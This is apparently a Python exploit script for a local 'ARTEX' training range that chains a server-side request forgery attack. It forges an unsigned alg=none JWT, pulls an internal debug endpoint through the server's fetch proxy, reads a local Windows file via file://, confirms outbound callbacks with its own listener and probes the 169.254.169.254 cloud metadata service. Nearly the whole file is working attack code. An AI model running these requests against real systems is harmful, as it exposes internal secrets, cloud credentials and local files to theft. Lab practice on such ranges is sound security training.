#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Clean, self-contained SSRF verification for ARTEX training range (port 8899 -> actual 8890)."""
import base64, json, socket, sys, threading, http.server, urllib.error, urllib.request

PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 8890
OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))  # never use env proxy

def req(url, headers=None, method="GET", data=None, timeout=8):
    h = dict(headers or {})
    body = None
    if data is not None:
        body = json.dumps(data).encode()
        h["Content-Type"] = "application/json"
    r = urllib.request.Request(url, headers=h, method=method, data=body)
    try:
        with OPENER.open(r, timeout=timeout) as resp:
            return resp.status, resp.read(8192).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read(8192).decode("utf-8", "replace")
    except Exception as e:
        return None, "%s: %s" % (type(e).__name__, e)

def b64(o):
    return base64.urlsafe_b64encode(json.dumps(o).encode()).rstrip(b"=").decode()

print("### 0) port probe")
for port in (8899, 8890):  # just informational
    try:
        s = socket.create_connection(("127.0.0.1", port), timeout=3); s.close()
        print("  port %d: OPEN" % port)
    except Exception as e:
        print("  port %d: CLOSED (%s)" % (port, type(e).__name__))

BASE = "http://127.0.0.1:%d" % PORT
print("\n### 1) level fingerprint /health")
print(" ", req(BASE + "/health"))

print("\n### 2) legit login alice/alice123")
st, body = req(BASE + "/api/login", method="POST", data={"username": "alice", "password": "alice123"})
print(" ", st, body[:200])
jwt = json.loads(body)["token"] if st == 200 else None
if not jwt:
    jwt = b64({"alg": "none"}) + "." + b64({"sub": "alice", "role": "user"}) + "."
    print("  fallback jwt(alg=none) =", jwt)
AUTH = {"Authorization": "Bearer " + jwt}

print("\n### 3) baseline: direct /api/internal/debug (should be 403 internal only)")
print(" ", req(BASE + "/api/internal/debug"))

print("\n### 4) SSRF: /api/fetch?url=<internal debug>  (server injects X-Internal-Token)")
st, body = req(BASE + "/api/fetch?url=" + urllib.parse.quote(BASE + "/api/internal/debug", safe=""), AUTH)
print(" ", st, body)

print("\n### 5) SSRF: file:///c:/windows/win.ini  (non-HTTP scheme / local file read)")
print(" ", req(BASE + "/api/fetch?url=" + urllib.parse.quote("file:///c:/windows/win.ini", safe=""), AUTH))

print("\n### 6) OAST callback proof (server makes real outbound request to our listener)")
hits = []
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        hits.append((self.path, dict(self.headers)))
        self.send_response(200); self.end_headers(); self.wfile.write(b"oast-ok")
    def log_message(self, *a): pass
srv = http.server.HTTPServer(("127.0.0.1", 0), H)
port = srv.server_address[1]
threading.Thread(target=srv.serve_forever, daemon=True).start()
print("  OAST listener 127.0.0.1:%d" % port)
print("  fetch result:", req(BASE + "/api/fetch?url=" + urllib.parse.quote("http://127.0.0.1:%d/ssrf-callback?probe=1" % port, safe=""), AUTH))
print("  OAST hits:", hits)

print("\n### 7) SSRF: cloud metadata 169.254.169.254 (informational)")
print(" ", req(BASE + "/api/fetch?url=" + urllib.parse.quote("http://169.254.169.254/latest/meta-data/", safe=""), AUTH, timeout=10))
